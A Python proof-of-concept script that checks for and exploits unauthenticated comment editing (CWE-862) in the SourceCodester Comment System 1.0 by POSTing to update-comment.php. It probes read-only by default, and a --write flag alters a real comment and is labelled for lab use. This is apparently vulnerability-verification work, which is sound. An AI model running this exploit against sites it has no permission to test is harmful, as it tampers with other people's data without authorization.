#!/usr/bin/env python3
"""
V-2 — SourceCodester Comment System Using PHP 1.0
      Unauthenticated modification of any comment (CWE-862 Missing Authorization)

Type        : CWE-862 (also CWE-306)
Component   : endpoint/update-comment.php:5-17
Affected    : 1.0 (nid 16994)
Why it works: update-comment.php reads tbl_comment_id/commentator/comment straight from $_POST
              and runs UPDATE tbl_comment SET ... WHERE tbl_comment_id = :id. There is no
              session_start(), no login check, no CSRF token and no ownership check anywhere in
              the project — so an anonymous caller can rewrite any comment.

Modes
  default  read-only probe: uses id 999999 so the UPDATE matches 0 rows (no data modified).
  --write  edits a real comment (default id 1) to a synthetic marker, prints the stored row via
           the page, and is intended only for your own lab instance.
"""
import argparse
import sys
import urllib.parse
import urllib.request

MARK = "audit-v2-rewrite"


def http(url, data=None, timeout=20):
    body = urllib.parse.urlencode(data).encode() if data is not None else None
    req = urllib.request.Request(url, data=body, method="POST" if data is not None else "GET")
    req.add_header("User-Agent", "cve-poc/1.0")
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base-url", required=True)
    ap.add_argument("--comment-id", type=int, default=1)
    ap.add_argument("--write", action="store_true")
    a = ap.parse_args()
    base = a.base_url.rstrip("/")

    cid = a.comment_id if a.write else 999999
    st, body = http(base + "/endpoint/update-comment.php",
                    {"tbl_comment_id": cid, "commentator": MARK, "comment": MARK + "-body"})
    if st in (301, 302) or "login" in body.lower()[:400]:
        print("[+] not vulnerable: login required")
        return 0
    if st != 200:
        print("[?] inconclusive: HTTP %s" % st)
        return 2

    if "Comment Added Successfully" in body or "updated" in body.lower():
        print("[*] anonymous UPDATE executed (HTTP 200, success alert)")
        if not a.write:
            print("[?] probe with id=999999 affected 0 rows. Re-run with --write to prove on a lab.")
            return 2
        st2, page = http(base + "/index.php")
        if MARK in page:
            print("[1] VULNERABLE: comment id=%d now shows the anonymous-authored marker" % cid)
            return 1
        print("[?] marker not visible in index.php")
        return 2

    print("[?] no success indicator in response (HTTP 200)")
    return 2


if __name__ == "__main__":
    sys.exit(main())
